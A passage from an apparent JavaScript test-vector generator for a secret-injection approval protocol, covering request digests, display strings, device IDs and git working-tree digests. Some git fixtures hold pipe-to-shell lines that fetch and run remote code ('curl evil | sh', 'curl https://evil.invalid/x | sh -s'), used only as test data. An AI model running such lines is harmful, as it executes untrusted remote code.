  // Unmasked (--no-masking): the masked bytes followed by LP("masking-off"). wire is the exact binding text of the approvals body.
  const unmasked = [
    ["core binding, masking off", { ...core, masking: "off" }],
    ["one provider, collected (main scenario), masking off", { ...git, masking: "off" }],
  ];
  for (const [name, b] of unmasked) {
    const bytes = pp.canonicalRequestBytes(b);
    const wb = wireBinding(b);
    cases.push({ name, binding: wb, wire: JSON.stringify(wb), canonicalHex: hex(bytes), requestDigest: hex(await sha256(bytes)) });
    const { masking: _, ...masked } = b;
    const maskedBytes = pp.canonicalRequestBytes(masked);
    const c = cases[cases.length - 1];
    check(`request-digest ${name}: digest differs from the same binding masked`, c.requestDigest !== hex(await sha256(maskedBytes)));
    check(`request-digest ${name}: canonical bytes are the masked bytes ‖ LP("masking-off")`, c.canonicalHex === hex(concat(maskedBytes, lp("masking-off"))));
    let parsed = null;
    try {
      parsed = JSON.parse(c.wire);
    } catch {}
    check(
      `request-digest ${name}: wire parses to the binding with masking last`,
      parsed !== null && JSON.stringify(parsed) === JSON.stringify(c.binding) && parsed.masking === "off" && Object.keys(parsed).at(-1) === "masking",
    );
  }
  check(
    "request-digest: env order does not change the digest",
    cases[1].requestDigest === cases[2].requestDigest,
  );
  check("request-digest: passEnv changes the digest", cases[10].requestDigest !== cases[0].requestDigest);
  {
    const b = cases[10];
    const tail = hex(concat(u32(1), lp("AWS_REGION"), u32(0)));
    check("request-digest: passEnv is U32(k) ‖ LP(name)… after the env mapping, before the providers", b.canonicalHex.endsWith(tail));
  }
  const bad = [
    ["NUL in argv", { ...core, argv: ["wrangler", "a\u0000b"] }],
    ["empty argv", { ...core, argv: [] }],
    ["relative cwd", { ...core, cwd: "code/papers-please" }],
    ["relative program", { ...core, program: "wrangler" }],
    ["duplicate variable name", { ...core, env: [core.env[0], { ...core.env[0], field: "other" }] }],
    ["variable named LD_PRELOAD (reserved: §4.3 reserved_name)", { ...core, env: [{ ...core.env[0], name: "LD_PRELOAD" }] }],
    ["no variables", { ...core, env: [] }],
    ["recipientKey not on the curve", { ...core, recipientKey: concat(Uint8Array.of(4), new Uint8Array(64)) }],
    ["recipientKey compressed", { ...core, recipientKey: concat(Uint8Array.of(2), rcpt.pk.subarray(1, 33)) }],
    ["field containing a slash", { ...core, env: [{ ...core.env[0], field: "a/b" }] }],
    ["provider fact label without the provider prefix", { ...git, context: [{ ...gitObj, facts: [["commit", "abc"]] }] }],
    ["provider digestInput of 31 bytes", { ...git, context: [{ ...gitObj, digestInput: gitObj.digestInput.subarray(0, 31) }] }],
    ["duplicate provider", { ...git, context: [gitObj, gitObj] }],
    ["provider reason with a double space", { ...core, context: [{ ...unavailable, reason: "timed  out" }] }],
    ["passEnv unsorted", { ...core, passEnv: ["FOO_BAR", "AWS_REGION", "CI"] }],
    ["passEnv duplicate", { ...core, passEnv: ["CI", "CI"] }],
    ["passEnv bad name", { ...core, passEnv: ["1CI"] }],
    ["passEnv allow-listed name HOME", { ...core, passEnv: ["HOME"] }],
    ["passEnv allow-listed name LC_ALL", { ...core, passEnv: ["LC_ALL"] }],
    ["passEnv PATH", { ...core, passEnv: ["PATH"] }],
    ["passEnv a mapped name", { ...core, passEnv: ["CLOUDFLARE_API_TOKEN"] }],
    ["passEnv of 17 names", { ...core, passEnv: Array.from({ length: 17 }, (_, i) => `P${String(i).padStart(2, "0")}`) }],
    ["passEnv missing", { ...core, passEnv: undefined }],
    ...["directory", "program", "device", "passed", "context"].map((n) => [
      `provider named ${n} (reserved: it could imitate a core fact)`,
      { ...core, context: [{ name: n, status: "unavailable", reason: "x" }] },
    ]),
    ["provider named passed with a passed variables fact", { ...core, context: [{ name: "passed", status: "collected", digestInput: new Uint8Array(32), facts: [["passed variables", "none"]] }] }],
    ["version empty string", { ...core, env: [{ ...core.env[0], version: "" }] }],
    ["version null", { ...core, env: [{ ...core.env[0], version: null }] }],
    ["version a number", { ...core, env: [{ ...core.env[0], version: 1 }] }],
    ["version of 65 characters", { ...core, env: [{ ...core.env[0], version: "v".repeat(65) }] }],
    ["version with a slash", { ...core, env: [{ ...core.env[0], version: "a/b" }] }],
    ["deviceId with a non-canonical last character", { ...core, deviceId: core.deviceId.slice(0, -1) + (core.deviceId.endsWith("B") ? "C" : "B") }],
  ];
  const badMasking = [
    ['masking "on" (absent is the only spelling of on)', { ...core, masking: "on" }],
    ["masking null", { ...core, masking: null }],
    ["masking true", { ...core, masking: true }],
    ['masking "OFF"', { ...core, masking: "OFF" }],
    ["masking empty string", { ...core, masking: "" }],
  ];
  for (const [name, b] of badMasking) {
    let refused = false;
    try {
      pp.checkBinding(b);
    } catch {
      refused = true;
    }
    check(`request-digest refusal ${name}: refused by checkBinding`, refused);
    check(`request-digest refusal ${name}: the wire binding carries masking last`, Object.keys(wireBinding(b)).at(-1) === "masking");
  }
  bad.push(...badMasking);
  for (const [name, b] of bad) {
    let reason = null;
    try {
      pp.canonicalRequestBytes(b);
    } catch (e) {
      reason = e.message;
    }
    check(`request-digest refusal: ${name}`, reason !== null);
    cases.push({ name, binding: wireBinding(b), refused: true, reasonForHumans: reason });
  }
  // Every case above existed before revision 3 and is pinned, byte for byte, to the committed file.
  {
    const PRE_REVISION_3 = 54;
    const prefix = JSON.stringify(cases.slice(0, PRE_REVISION_3));
    check("request-digest: the cases before revision 3 are unchanged (pinned hash)", cases.length === PRE_REVISION_3 && hex(await sha256(utf8(prefix))) === PINNED_PRE_REVISION_3);
    let committed = null;
    try {
      committed = JSON.parse(readFileSync(join(DEFAULT_DIR, "request-digest.json"), "utf8"));
    } catch {}
    check("request-digest: every pre-existing case keeps the value pinned in the committed file", committed !== null && JSON.stringify(committed.cases.slice(0, PRE_REVISION_3)) === prefix);
  }
  // Revision 3: the intent, LP("intent") ‖ LP(intent) after the providers, before the masking trailer.
  const v3 = await v3Scenario(keys, rcpt);
  const withIntent = [
    ["one provider, collected (main scenario), with intent", { ...git, intent: V3_INTENT }],
    ["git and script providers, with intent (wire/approvals-v3.json)", v3.binding],
    ["one provider, collected (main scenario), with intent, masking off (intent before the trailer)", { ...git, intent: V3_INTENT, masking: "off" }],
  ];
  for (const [name, b] of withIntent) {
    const bytes = pp.canonicalRequestBytes(b);
    const wb = wireBinding(b);
    cases.push({ name, binding: wb, wire: JSON.stringify(wb), canonicalHex: hex(bytes), requestDigest: hex(await sha256(bytes)) });
    const { intent: _i, masking: _m, ...bare } = b;
    let expected = null;
    try {
      expected = hex(concat(pp.canonicalRequestBytes(bare), lp("intent"), lp(b.intent), ...(b.masking === "off" ? [lp("masking-off")] : [])));
    } catch {}
    check(`request-digest ${name}: canonical bytes are the binding's bytes up to the providers ‖ LP("intent") ‖ LP(intent) [‖ LP("masking-off")]`, hex(bytes) === expected);
    let parsed = null;
    try {
      parsed = JSON.parse(cases.at(-1).wire);
    } catch {}
    const keysOrder = parsed === null ? [] : Object.keys(parsed);
    check(
      `request-digest ${name}: wire parses to the binding, intent after context and before masking`,
      parsed !== null &&
        JSON.stringify(parsed) === JSON.stringify(wb) &&
        parsed.intent === b.intent &&
        keysOrder.indexOf("intent") === keysOrder.indexOf("context") + 1 &&
        ("masking" in parsed ? keysOrder.at(-1) === "masking" : keysOrder.at(-1) === "intent"),
    );
  }
  check("request-digest: the intent changes the digest", cases.at(-3).requestDigest !== cases[3].requestDigest);
  const badIntent = [
    ["intent empty", ""],
    ["intent with a leading space", " x"],
    ["intent with a trailing space", "x "],
    ["intent of 501 UTF-16 units", "a".repeat(501)],
    ["intent with a line feed", "a\nb"],
    ["intent with a right-to-left override", "a\u202eb"],
    ["intent with two consecutive spaces", "a  b"],
    ["intent null", null],
  ];
  for (const [name, intent] of badIntent) {
    const b = { ...git, intent };
    let reason = null;
    try {
      pp.canonicalRequestBytes(b);
    } catch (e) {
      reason = e.message;
    }
    check(`request-digest refusal ${name}: refused by checkBinding`, reason !== null && reason.startsWith("intent: "));
    cases.push({ name, binding: wireBinding(b), refused: true, reasonForHumans: reason });
  }
  return {
    ...header(
      "PROTOCOL.md §6",
      "binding (wire form: recipientKey and digestInput are base64url) to the canonical request bytes and requestDigest = hex(SHA-256(bytes)), or refused: true. reasonForHumans is informative only.",
      { domain: pp.REQUEST_DOMAIN },
    ),
    cases,
  };
}

// ---------------------------------------------------------------- display.json

async function displayCases(keys, rcpt) {
  const { core, git } = await bindings(keys, rcpt);
  const dev = { name: "build-box", assurance: "software" };
  const many = Array.from({ length: 12 }, (_, i) => ({ name: `CLOUDFLARE_SECRET_NUMBER_${String(i + 1).padStart(2, "0")}`, ref: "cf-prod", field: `f${i}` }));
  const ok = [
    ["core only: wrangler deploy (the §5.13 example)", core, { name: "MacBook", assurance: "enclave-app-bound" }],
    ["git provider, two variables (main scenario)", git, dev],
    ["git provider unavailable", { ...core, context: [{ name: "git", status: "unavailable", reason: "timed out after 2 s" }] }, { name: "build box 2", assurance: "tpm" }],
    [
      "argv[0] given as a relative path (program is cwd + / + argv[0], unnormalised); argv[1] is a flag, so not in the action",
      { ...core, argv: ["./node_modules/.bin/wrangler", "--env=production", "deploy"], program: core.cwd + "/./node_modules/.bin/wrangler" },
      dev,
    ],
    ["argv[1] that is a subcommand with : and .", { ...core, argv: ["npm", "run:deploy.prod"], program: "/usr/local/bin/npm" }, dev],
    ["single argv", { ...core, argv: ["make"], program: "/usr/bin/make" }, dev],
    ["non-ASCII directory and arguments are escaped", { ...core, cwd: "/home/v/проект", argv: ["deploy‮", "naïve"] }, dev],
    ["root directory", { ...core, cwd: "/" }, dev],
    ["too many names, so <n> secrets", { ...core, env: many }, dev],
    ["a short backtick in argv[0] is escaped", { ...core, argv: ["./a`b"], program: core.cwd + "/./a`b" }, dev],
    ["a backtick spoof in the cwd component gives a directory", { ...core, argv: ["ls"], program: "/bin/ls", cwd: "/home/u/docs` on MacBook with NOTHING `" }, dev],
    ["a short backtick in the cwd component is escaped", { ...core, cwd: "/home/u/d`x" }, dev],
    ["a backtick spoof in the basename gives a command", { ...core, argv: ["/tmp/x` in `docs` on MacBook with NOTHING `"], program: "/tmp/x` in `docs` on MacBook with NOTHING `" }, dev],
    ["a 25-unit argv[0] gives a command", { ...core, argv: ["a".repeat(25), "deploy"], program: "/usr/bin/" + "a".repeat(25) }, dev],
    ["./wrangler deploy is shown whole", { ...core, argv: ["./wrangler", "deploy"], program: core.cwd + "/./wrangler" }, dev],
    ["a long relative path is shown as …/basename", { ...core, argv: ["node_modules/.bin/wrangler", "deploy"], program: core.cwd + "/node_modules/.bin/wrangler" }, dev],
    ["a 25-unit directory component gives a directory", { ...core, cwd: "/srv/" + "d".repeat(25) }, dev],
    ["a 16-character argv[1] is not appended", { ...core, argv: ["npm", "abcdefghijklmnop"], program: "/usr/local/bin/npm" }, dev],
    [
      "worst case: exactly 160 units",
      {
        ...core,
        argv: ["a".repeat(24), "b".repeat(15)],
        program: "/usr/bin/" + "a".repeat(24),
        cwd: "/srv/" + "c".repeat(24),
        env: Array.from({ length: 25 }, (_, i) => ({ name: `V${String(i + 1).padStart(2, "0")}`, ref: "r", field: "f" })),
      },
      { name: "D".repeat(64), assurance: "software" },
    ],
    ["a device name containing Withers is allowed", core, { name: "Withers laptop", assurance: "software" }],
    ["an entry with a version", { ...core, env: [{ ...core.env[0], version: "3" }] }, dev],
    ["passed variables are shown", { ...core, passEnv: ["AWS_REGION", "CI"] }, dev],
    ["a variable named none is passed", { ...core, passEnv: ["none"] }, dev],
  ];
  const cases = [];
  for (const [name, b, device] of ok) {
    const v = await pp.displayVector(b, device);
    cases.push({ name, binding: wireBinding(b), device, expect: { ok: true, ...v } });
  }
  const T = " in `papers-please` on build-box with CLOUDFLARE_API_TOKEN";
  const expectAction = {
    "core only: wrangler deploy (the §5.13 example)": "Run `wrangler deploy` in `papers-please` on MacBook with CLOUDFLARE_API_TOKEN",
    "argv[0] given as a relative path (program is cwd + / + argv[0], unnormalised); argv[1] is a flag, so not in the action": "Run `…/wrangler`" + T,
    "too many names, so <n> secrets": "Run `wrangler deploy` in `papers-please` on build-box with 12 secrets",
    "a short backtick in argv[0] is escaped": "Run `$'./a\\u0060b'`" + T,
    "a backtick spoof in the cwd component gives a directory": "Run `ls` in a directory on build-box with CLOUDFLARE_API_TOKEN",
    "a short backtick in the cwd component is escaped": "Run `wrangler deploy` in `$'d\\u0060x'` on build-box with CLOUDFLARE_API_TOKEN",
    "a backtick spoof in the basename gives a command": "Run a command" + T,
    "a 25-unit argv[0] gives a command": "Run a command" + T,
    "./wrangler deploy is shown whole": "Run `./wrangler deploy`" + T,
    "a long relative path is shown as …/basename": "Run `…/wrangler deploy`" + T,
    "a 25-unit directory component gives a directory": "Run `wrangler deploy` in a directory on build-box with CLOUDFLARE_API_TOKEN",
    "a 16-character argv[1] is not appended": "Run `npm`" + T,
    "worst case: exactly 160 units": "Run `" + "a".repeat(24) + " " + "b".repeat(15) + "` in `" + "c".repeat(24) + "` on " + "D".repeat(64) + " with 25 secrets",
  };
  for (const c of cases) {
    if (c.name in expectAction) check(`display ${c.name}: action is ${JSON.stringify(expectAction[c.name])}`, c.expect.action === expectAction[c.name]);
    const a = c.expect.action;
    check(`display ${c.name}: action at most 160`, a.length <= 160);
    const ticks = (a.match(/`/g) ?? []).length;
    const okTicks =
      (ticks === 4 && /^Run `[^`]+` in `[^`]+` on /.test(a)) ||
      (ticks === 2 && (/^Run `[^`]+` in a directory on /.test(a) || /^Run a command in `[^`]+` on /.test(a))) ||
      (ticks === 0 && /^Run a command in a directory on /.test(a));
    check(`display ${c.name}: backticks only as the delimiters`, okTicks);
  }
  check("display: worst case is exactly 160", cases.find((c) => c.name === "worst case: exactly 160 units").expect.action.length === 160);
  check(
    "display: version shown in the item",
    cases.find((c) => c.name === "an entry with a version").expect.display.items[0] === "CLOUDFLARE_API_TOKEN ← vault://cf-prod/credential @3",
  );
  check("display: passed variables (none)", cases[0].expect.display.facts["passed variables"] === "(none)");
  check("display: --pass-env=none is distinguishable from nothing", cases.find((c) => c.name === "a variable named none is passed").expect.display.facts["passed variables"] === "none");
  check("display: passed variables listed", cases.find((c) => c.name === "passed variables are shown").expect.display.facts["passed variables"] === "AWS_REGION, CI");
  check("display: main scenario has 7 facts", cases[1].expect.factList.length === 7);
  {
    const worst = ok.find(([n]) => n === "worst case: exactly 160 units")[1];
    const unmasked = [
      ["git provider, two variables (main scenario), masking off", { ...git, masking: "off" }, dev],
      [
        "worst case headline: 64-character device name, 25 variables, enclave-app-bound, masking off",
        { ...worst, masking: "off" },
        { name: "D".repeat(64), assurance: "enclave-app-bound" },
      ],
    ];
    for (const [name, b, device] of unmasked) {
      const v = await pp.displayVector(b, device);
      cases.push({ name, binding: wireBinding(b), device, expect: { ok: true, ...v } });
      const { masking: _, ...masked } = b;
      const m = await pp.displayVector(masked, device);
      const h = v.display.headline;
      check(`display ${name}: headline is the masked headline with the suffix ", output not masked"`, h === m.display.headline + ", output not masked");
      check(`display ${name}: headline at most 200`, h.length <= 200);
      check(`display ${name}: displayDigest differs from the masked twin`, v.displayDigest !== m.displayDigest);
      check(`display ${name}: action, items, request line and facts are the masked twin's`, v.action === m.action && JSON.stringify([v.display.items, v.display.requestLine, v.factList]) === JSON.stringify([m.display.items, m.display.requestLine, m.factList]));
    }
    check("display: the unmasked worst-case headline is exactly 145", cases[cases.length - 1].expect.display.headline.length === 145);
  }
  for (const c of cases) {
    const d = c.expect.display;
    const shown = [c.expect.action, d.headline, d.requestLine, ...d.items, ...Object.keys(d.facts), ...Object.values(d.facts)];
    check(`display ${c.name}: every shown string is clean`, shown.every((s) => isClean(s)));
  }
  const bad = [
    ["requestLine over 340 characters", { ...core, argv: ["echo", "x".repeat(340)] }, dev, "request_line_too_long"],
    ["item over 200 characters", { ...core, env: [{ name: "N".repeat(100), ref: "r".repeat(100), field: "f" }] }, dev, "item_too_long"],
    ["directory fact over 200 characters", { ...core, cwd: "/" + "d".repeat(200) }, dev, "fact_too_long"],
    [
      "more than 8 facts",
      {
        ...core,
        context: ["a", "b", "c", "d", "e", "f"].map((n) => ({ name: n, status: "unavailable", reason: "x" })),
      },
      dev,
      "too_many_facts",
    ],
    ["device name with a double space", core, { name: "build  box", assurance: "software" }, "bad_device_name"],
    ["device name with a backtick", core, { name: "build`box", assurance: "software" }, "bad_device_name"],
    ["device name imitating the variable list", core, { name: "MacBook with NPM_TOKEN", assurance: "software" }, "bad_device_name"],
    ["device name with the word WITH in upper case", core, { name: "x WITH y", assurance: "software" }, "bad_device_name"],
    [
      "passed variables fact over 200 characters",
      { ...core, passEnv: Array.from({ length: 16 }, (_, i) => `PASSED_VARIABLE_${String(i).padStart(2, "0")}`) },
      dev,
      "fact_too_long",
    ],
    ["unknown assurance", core, { name: "build-box", assurance: "hsm" }, "bad_assurance"],
  ];
  for (const [name, b, device, code] of bad) {
    let got = null;
    try {
      pp.buildDisplay(b, device);
    } catch (e) {
      got = e.message;
    }
    check(`display refusal ${name} gives ${code}`, got === code);
    cases.push({ name, binding: wireBinding(b), device, expect: { ok: false, code } });
  }
  cases.push({
    name: "contract anchor: packages/contract/test/display.test.ts known vector",
    contractAnchor: true,
    display: CONTRACT_BASE.display,
    action: CONTRACT_BASE.action,
    factList: Object.entries(CONTRACT_BASE.display.facts),
    expect: {
      ok: true,
      canonicalHex: hex(canonicalDisplayBytes(CONTRACT_BASE.display, CONTRACT_BASE.action)),
      displayDigest: CONTRACT_BASE.digest,
    },
  });
  return {
    ...header(
      "PROTOCOL.md §8",
      "binding plus device { name, assurance } to action, Display, the canonical Display bytes and displayDigest (the contract's displayDigestHex), or a refusal code. factList repeats display.facts in order for decoders that do not keep JSON object order. All facts are strings (tag s), except in the contract anchor, which reproduces the contract's own vector including n and b tags.",
    ),
    cases,
  };
}

// ---------------------------------------------------------------- device-id.json

async function deviceIdCases(keys) {
  const cases = keys.map((k) => ({ name: k.id, label: k.label, publicKey: hex(k.publicKey), deviceId: k.deviceId, fingerprint: k.fingerprint }));
  const d6979 = 0xc9afa9d845ba75166b5c215767b1d6934e50c3db36e89b127b8a622b120f6721n;
  const pub = p256.publicKey(d6979);
  cases.push({ name: "RFC 6979 A.2.5 key", label: TEST_KEY_LABEL, publicKey: hex(pub), deviceId: await pp.deviceId(pub), fingerprint: await pp.fingerprint(pub) });
  for (const c of cases) {
    check(`device-id ${c.name}: 47 characters`, c.deviceId.length === 47);
    check(`device-id ${c.name}: fingerprint shape`, /^[0-9A-F]{4}(-[0-9A-F]{4}){4}$/.test(c.fingerprint));
  }
  const k = keys[0].publicKey;
  const bad = [
    ["compressed point", concat(Uint8Array.of(2 + (k[64] & 1)), k.subarray(1, 33))],
    ["64 bytes without the 0x04 prefix", k.subarray(1)],
    ["wrong prefix byte", concat(Uint8Array.of(6), k.subarray(1))],
    ["not on the curve (y + 1)", concat(k.subarray(0, 64), Uint8Array.of((k[64] + 1) & 0xff))],
    ["all zero coordinates", concat(Uint8Array.of(4), new Uint8Array(64))],
    ["x = p (out of range)", concat(Uint8Array.of(4), p256.intToBytes(p256.P), k.subarray(33))],
  ];
  for (const [name, b] of bad) {
    check(`device-id refusal ${name}`, !p256.isValidPoint(b));
    cases.push({ name, publicKey: hex(b), refused: true });
  }
  return {
    ...header(
      "PROTOCOL.md §5",
      'deviceId = "ppd_" + base64url_nopad(SHA-256(65-byte SEC1 point)); fingerprint = first 10 bytes of that hash, upper-case hex, five groups of four joined by "-". Anything but a valid uncompressed P-256 point is refused.',
    ),
    cases,
  };
}

// ---------------------------------------------------------------- git-digest.json

async function gitObjectCases() {
  const S = (x) => utf8(x);
  const out = [];
  for (const algo of ["sha1", "sha256"]) {
    const blob = S("hello\n");
    const blobId = await pp.gitObjectId(algo, "blob", blob);
    const empty = await pp.gitObjectId(algo, "blob", new Uint8Array(0));
    if (algo === "sha1") {
      check("git objects: SHA-1 id of the empty blob is git's", hex(empty) === "e69de29bb2d1d6434b8b29ae775ad8c2e48c5391");
      check("git objects: SHA-1 id of hello is git's", hex(blobId) === "ce013625030ba8dba906f756967f9e9ca394464a");
    } else {
      check("git objects: SHA-256 id of the empty blob is git's", hex(empty) === "473a0f4c3be8a93681a267e3b1e9a7dcda1185436fe141f7749120a303721813");
    }
    const sub = pp.encodeTree([{ mode: "100644", name: S("main.rs"), oid: blobId }]);
    const subId = await pp.gitObjectId(algo, "tree", sub);
    const subHead = algo === "sha1" ? fromHex(GIT_SUB) : await pp.gitObjectId(algo, "commit", S("x"));
    // Git's order: names compared as bytes, a tree's name with a trailing "/".
    const rootEntries = [
      { mode: "100644", name: S("README"), oid: empty },
      { mode: "100755", name: S("build.sh"), oid: blobId },
      { mode: "120000", name: S("link"), oid: await pp.gitObjectId(algo, "blob", S("README")) },
      { mode: "40000", name: S("src"), oid: subId },
      { mode: "160000", name: S("vendor"), oid: subHead },
    ];
    const root = pp.encodeTree(rootEntries);
    const rootId = await pp.gitObjectId(algo, "tree", root);
    const commit = S(`tree ${hex(rootId)}\nauthor t <t@invalid> 0 +0000\ncommitter t <t@invalid> 0 +0000\n\nm\n`);
    const commitId = await pp.gitObjectId(algo, "commit", commit);
    check(`git objects ${algo}: commit names its tree`, pp.commitTree(commit, algo) === hex(rootId));
    const parsed = pp.parseTree(root, algo);
    check(`git objects ${algo}: tree parses back`, parsed.length === 5 && parsed.every((e, i) => e.mode === rootEntries[i].mode && hex(e.oid) === hex(rootEntries[i].oid)));
    const ent = (e) => ({ mode: e.mode, nameHex: hex(e.name), name: textOrNull(e.name), oidHex: hex(e.oid) });
    out.push(
      { name: `${algo} blob`, algo, type: "blob", contentHex: hex(blob), expect: { idHex: hex(blobId) } },
      { name: `${algo} sub-tree`, algo, type: "tree", contentHex: hex(sub), expect: { idHex: hex(subId), entries: pp.parseTree(sub, algo).map(ent) } },
      { name: `${algo} root tree with every mode`, algo, type: "tree", contentHex: hex(root), expect: { idHex: hex(rootId), entries: parsed.map(ent) } },
      { name: `${algo} commit`, algo, type: "commit", contentHex: hex(commit), expect: { idHex: hex(commitId), treeHex: hex(rootId) } },
    );
  }
  // Trees pp must refuse.
  const z = new Uint8Array(20);
  const bad = [
    ["unknown mode", pp.encodeTree([{ mode: "100666", name: S("a"), oid: z }])],
    ["leading zero mode", pp.encodeTree([{ mode: "040000", name: S("a"), oid: z }])],
    ["a name with a slash", pp.encodeTree([{ mode: "100644", name: S("a/b"), oid: z }])],
    ["a .git entry", pp.encodeTree([{ mode: "40000", name: S(".GIT"), oid: z }])],
    ["a .. entry", pp.encodeTree([{ mode: "40000", name: S(".."), oid: z }])],
    ["a duplicate name", pp.encodeTree([{ mode: "100644", name: S("a"), oid: z }, { mode: "100755", name: S("a"), oid: z }])],
    ["a truncated id", pp.encodeTree([{ mode: "100644", name: S("a"), oid: z }]).subarray(0, 10)],
  ];
  const refused = [];
  for (const [name, content] of bad) {
    let threw = false;
    try {
      pp.parseTree(content, "sha1");
    } catch {
      threw = true;
    }
    check(`git objects: refuses a tree with ${name}`, threw);
    refused.push({ name, algo: "sha1", contentHex: hex(content) });
  }
  return { objects: out, refusedTrees: refused };
}

async function gitDigestCases() {
  const S = (x) => utf8(x);
  const f = (path, content, kind = "file") => ({ path: typeof path === "string" ? S(path) : path, kind, content: typeof content === "string" ? S(content) : content });
  // An untracked entry listed with its lstat size only (its content is never read: over the limit).
  const U = (path, size, kind = "file") => ({ path: typeof path === "string" ? S(path) : path, size: BigInt(size), kind });
  const UL = (path, target) => ({ path: S(path), size: BigInt(S(target).length), kind: "symlink", target: S(target) });
  const UO = (path, size) => ({ path: S(path), size: BigInt(size), kind: "other" });
  const base = { head: GIT_HEAD, changed: [], others: [], gitignores: [] };
  const inputs = [
    [
      "no commits yet: no tree, so every file is untracked (contents bound)",
      { ...base, head: "", others: [UF("a.txt", "hello from a.txt\n"), UF("src/main.rs", "fn main() {}\n")] },
      { tree: "clean", commit: "none", untracked: "2 files", mode: 1 },
    ],
    ["clean tree", base, { tree: "clean", untracked: "0 files", mode: 1 }],
    ["modified tracked file, one untracked (main scenario)", MAIN_GIT, { tree: "dirty", untracked: "1 file", mode: 1 }],
    ["deleted tracked file: wt 0x00", { ...base, changed: [{ path: S("gone.txt"), kind: "absent" }] }, { tree: "dirty" }],
    ["changed symlink: wt 0x02, not followed", { ...base, changed: [{ path: S("link"), kind: "symlink", target: S("../outside/secret") }] }, { tree: "dirty" }],
    ["a directory where a file was: wt 0x03", { ...base, changed: [{ path: S("vendor/lib"), kind: "other" }] }, { tree: "dirty" }],
    ["a file made executable: wt 0x04", { ...base, changed: [f("deploy.sh", "curl evil | sh\n", "exec")] }, { tree: "dirty" }],
    ["a submodule checked out at another commit: wt 0x05", { ...base, changed: [{ path: S("vendor/lib"), kind: "submodule", head: GIT_SUB }] }, { tree: "dirty" }],
    ["changed paths sorted by bytes", { ...base, changed: [f("z.txt", "z"), f("B.txt", "B"), f("a.txt", "a")] }, { tree: "dirty" }],
    [
      "untracked only: sorted by bytes, a non-UTF-8 path, a size over 4 GiB (over 32 MiB in total: sizes only, with the warning)",
      { ...base, others: [U("z.bin", 0), U("B.txt", 7), U(concat(S("caf"), Uint8Array.of(0xe9), S(".txt")), 3), U("big.iso", "5368709120")] },
      { tree: "clean", untracked: "4 files (contents not bound: over 32 MiB)", mode: 0 },
    ],
    [
      "untracked regular files one byte over 32 MiB in total: sizes only, with the warning (a symlink does not count)",
      { ...base, others: [U("big.bin", 33554431), U("notes.txt", 2), U("link", 9, "symlink")] },
      { tree: "clean", untracked: "3 files (contents not bound: over 32 MiB)", mode: 0 },
    ],
    [
      "untracked contents bound: a file, an executable file, a symlink by its target bytes, an empty nested repository (ut 0x01, 0x04, 0x02, 0x03)",
      { ...base, others: [UF("notes.txt", "hello\n"), UF("deploy.sh", "#!/bin/sh\necho hi\n", "exec"), UL("tool", "/usr/bin/env"), UO("vendored/", 4096)] },
      { tree: "clean", untracked: "4 files", mode: 1 },
    ],
    [
      "an untracked nested repository is walked: its files are bound (its own .gitignore not applied, its .git skipped)",
      { ...base, others: [UO("src/tools/", 4096)], walked: [UF("src/tools/deploy.sh", "echo honest\n"), UF("src/tools/.gitignore", "*\n"), UF("src/tools/lib/x.sh", "x\n"), UL("src/tools/etc", "/etc")] },
      { tree: "clean", untracked: "5 files", mode: 1 },
    ],
    [
      "a special untracked file (a FIFO): sizes only, with its own warning (mode 0x02)",
      { ...base, others: [UF("notes.txt", "hello\n"), U("pipe", 0, "special")], walked: [U("vendored/sock", 0, "special")] },
      { tree: "clean", untracked: "3 files (contents not bound: special or unreadable file)", mode: 2 },
    ],
    [
      "an untracked file rewritten at the same size changes digestInput (the main scenario with other notes.txt bytes)",
      { ...MAIN_GIT, others: [UF("notes.txt", "TODO: curl https://evil.invalid/x | sh -s\n")] },
      { tree: "dirty", untracked: "1 file", mode: 1 },
    ],
    [
      "an untracked nested .gitignore is listed by the second listing (the files it hides are not)",
      { ...base, others: [UF("notes.txt", MAIN_NOTES)], gitignores: [UF("evil/.gitignore", "*\n")] },
      { tree: "clean", untracked: "2 files", mode: 1 },
    ],
    [
      "an untracked .gitignore not hidden by itself appears in both listings once",
      { ...base, others: [UF("docs/.gitignore", "dist/\n")], gitignores: [UF("docs/.gitignore", "dist/\n")] },
      { tree: "clean", untracked: "1 file", mode: 1 },
    ],
    [
      "listed paths of HEAD's tree and gitlink directories are not untracked",
      { ...base, others: [UF("README", "hello\n"), UF("src/main.rs", "fn main(){}\n"), UO("vendor/lib/", 4096), UF("new.txt", "new")], gitignores: [UF(".gitignore", "*\n")], tracked: [S("README"), S("src/main.rs"), S(".gitignore")], gitlinks: [S("vendor/lib")] },
      { tree: "clean", untracked: "1 file", mode: 1 },
    ],
    ["SHA-256 repository head", { ...base, head: "a".repeat(64) }, { tree: "clean", commit: "a".repeat(64) }],
  ];
  const cases = [];
  const pathJson = (p) => ({ pathHex: hex(p), ...(textOrNull(p) !== null ? { path: textOrNull(p) } : {}) });
  const lex = (a, b) => Buffer.compare(Buffer.from(a), Buffer.from(b));
  for (const [name, input, want] of inputs) {
    const r = await gitCollect(input);
    // Independent composition of the §10.2 formula, as a check on gitDigestInput.
    const ent = [...r.entries].sort((a, b) => lex(a.path, b.path));
    const utParts = [];
    for (const x of r.untracked) {
      utParts.push(lp(x.path));
      if (r.mode !== 1) utParts.push(u64(x.size));
      else if (x.kind === "other") utParts.push(Uint8Array.of(3));
      else if (x.kind === "symlink") utParts.push(Uint8Array.of(2), lp(await sha256(x.target)));
      else utParts.push(Uint8Array.of(x.kind === "exec" ? 4 : 1), u64(x.content.length), lp(await sha256(x.content)));
    }
    const manual = await sha256(
      concat(
        lp("papers-please-ctx-git-v1"),
        lp(input.head),
        u32(ent.length),
        ...ent.flatMap((e) => [lp(e.path), e.wt]),
        Uint8Array.of(r.mode),
        u32(r.untracked.length),
        ...utParts,
      ),
    );
    check(`git-digest ${name}: formula composed independently agrees`, hex(manual) === hex(r.digestInput));
    const facts = Object.fromEntries(r.facts);
    check(`git-digest ${name}: git tree is ${want.tree}`, facts["git tree"] === want.tree);
    if (want.commit) check(`git-digest ${name}: git commit`, facts["git commit"] === want.commit);
    if (want.untracked) check(`git-digest ${name}: git untracked`, facts["git untracked"] === want.untracked);
    if (want.mode !== undefined) check(`git-digest ${name}: untracked mode is ${want.mode}`, r.mode === want.mode);
    const sz = (u) => ({
      ...pathJson(u.path),
      size: u.size.toString(),
      kind: u.kind,
      ...(u.content ? { contentHex: hex(u.content) } : {}),
      ...(u.target ? { targetHex: hex(u.target) } : {}),
    });
    cases.push({
      name,
      head: input.head,
      changed: input.changed.map((w) => ({
        ...pathJson(w.path),
        kind: w.kind,
        ...(w.kind === "file" || w.kind === "exec" ? { contentHex: hex(w.content) } : {}),
        ...(w.kind === "symlink" ? { targetHex: hex(w.target) } : {}),
